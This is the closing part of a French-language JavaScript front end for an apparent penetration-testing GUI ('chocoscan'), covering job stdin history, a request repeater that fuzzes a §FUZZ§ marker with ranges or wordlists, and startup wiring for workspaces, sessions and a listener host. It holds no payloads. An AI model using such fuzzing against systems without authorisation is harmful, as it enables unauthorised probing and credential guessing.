    if (ev.key === "ArrowUp") st.idx = Math.max(0, st.idx - 1);
    else st.idx = Math.min(st.items.length, st.idx + 1);
    $("#stdin").value = st.idx < st.items.length ? st.items[st.idx] : "";
  });
  $("#stdin-form").onsubmit = (e) => {
    e.preventDefault();
    const val = $("#stdin").value;
    if (S.job && val) {
      const st = (STDIN_HIST[S.job] ||= { items: [], idx: 0 });
      if (st.items[st.items.length - 1] !== val) st.items.push(val);
      if (st.items.length > 100) st.items.shift();
      st.idx = st.items.length;
    }
    sendStdin(val + "\n");
    $("#stdin").value = "";
  };
}

function repeaterBatchBox(readCur, fillCur) {
  const vals = h("textarea", { rows: 5, class: "mono", spellcheck: "false", placeholder: "1..30\nou une valeur par ligne :\nadmin\nguest\ntest" });
  const runBtn = h("button", { type: "button", class: "small" }, "Lancer la série");
  const tbl = h("div", {});
  runBtn.onclick = async () => {
    const cur = readCur();
    runBtn.disabled = true; runBtn.textContent = "Envoi…";
    try {
      const res = await api(`/api/workspaces/${S.ws}/repeater/fuzz`, {
        method: "POST",
        body: { ...cur, values: vals.value },
      });
      const items = res.items || [];
      const counts = new Map();
      for (const x of items) counts.set(x.size, (counts.get(x.size) || 0) + 1);
      const modeSize = [...counts.entries()].sort((a, b) => b[1] - a[1])[0]?.[0];
      tbl.replaceChildren(h("table", { class: "fuzz-table" },
        h("tr", {}, ["Valeur", "Statut", "Taille", "Temps", ""].map((x) => h("th", {}, x))),
        items.map((x) => h("tr", { class: x.size !== modeSize ? "fuzz-diff" : "" },
          h("td", { class: "mono" }, x.value),
          h("td", {}, h("span", { class: x.status ? `st-${String(x.status)[0]}` : "st-5" }, x.error ? "err" : String(x.status))),
          h("td", {}, `${x.size} o`),
          h("td", { class: "muted" }, `${x.elapsed_ms} ms`),
          h("td", {}, h("button", { type: "button", class: "ghost small", onclick: () => {
            fillCur({ ...cur, url: x.url, headers: x.headers, body: x.body });
            toast(`Requête chargée (${x.value})`);
          } }, "Charger"))))));
    } catch (err) { toast(err.message, true); }
    finally { runBtn.disabled = false; runBtn.textContent = "Lancer la série"; }
  };
  const box = h("div", { class: "panel rep-inline" },
    h("p", { class: "muted small" }, "Place le marqueur ", h("code", {}, "§FUZZ§"), " dans l'URL, un en-tête ou le corps, puis indique une plage (", h("code", {}, "1..50"), ") ou une liste de valeurs (200 max, dans le scope)."),
    vals,
    h("div", { class: "rep-line" }, runBtn,
      h("button", { type: "button", class: "ghost small", onclick: () => box.remove() }, "Fermer")),
    tbl);
  return { box, focusEl: vals };
}

// ── Démarrage ─────────────────────────────────────────────────────────────────
async function init() {
  if (!TOKEN) {
    document.body.replaceChildren(h("div", { class: "empty" }, h("h2", {}, "Jeton manquant"),
      h("p", {}, "Ouvre l'URL complète affichée dans le terminal au lancement de « chocoscan gui »."))); return;
  }
  try { S.reg = await api("/api/tools"); } catch (e) {
    document.body.replaceChildren(h("div", { class: "empty" }, h("h2", {}, "Accès refusé"), h("p", {}, e.message))); return;
  }
  S.lhost = S.reg.lhost;
  loadWordlists();
  $("#ws-select").onchange = (e) => openWorkspace(e.target.value);
  $("#ws-new").onclick = $("#ws-new-2").onclick = newWorkspaceDialog;
  $("#hosts-chip").onclick = hostsDialog;
  $("#prefs-btn").onclick = prefsDialog;
  $("#remote-btn").onclick = remoteDialog;
  if ($("#brand-mascot")) $("#brand-mascot").onclick = noctaliGalleryDialog;
  $("#overview-btn").onclick = overviewDialog;
  $("#repeater-btn").onclick = () => (S.ws ? repeaterDialog() : toast("Choisis d'abord une cible", true));
  if ($("#codec-btn")) $("#codec-btn").onclick = () => codecDialog("");
  $("#sessions-btn").onclick = $("#sessions-btn-2").onclick = sessionsDialog;
  $("#ai-toggle").onclick = toggleAi;
  $("#quest-toggle").onclick = toggleQuests;
  $("#console-ai").onclick = () => S.job && aiAsk({ kind: "job", job: S.job });
  $("#console-triage").onclick = () => S.job && aiAsk({ kind: "triage", job: S.job });
  $("#console-stop").onclick = () => api(`/api/workspaces/${S.ws}/jobs/${S.job}`, { method: "DELETE" });
  $("#flt").oninput = scheduleConsole;
  $("#flt-imp").onchange = $("#flt-inv").onchange = renderConsole;
  $("#flt-pin").onclick = pinConsole;
  $("#flt-proof").onclick = proofFromConsole;
  $("#flt-copy").onclick = () => copy(visibleLines().out.map(([l]) => l.plain).join("\n"));
  setupTerminalControls();
  window.addEventListener("resize", schedulePtyResize);
  document.querySelectorAll("#tool-tabs .tab").forEach((b) => (b.onclick = () => showPane(b.dataset.pane)));
  $("#tool-close").onclick = () => $("#dlg-tool").close();
  $("#pane-create").onsubmit = submitTool;
  $("#pane-create").elements.cmd.oninput = updateVars;
  $("#pane-import").onsubmit = submitImport;
  $("#gh-form").onsubmit = analyzeRepo;
  connect();
  refreshRemoteBtn();
  await loadWorkspaces();
}
init();
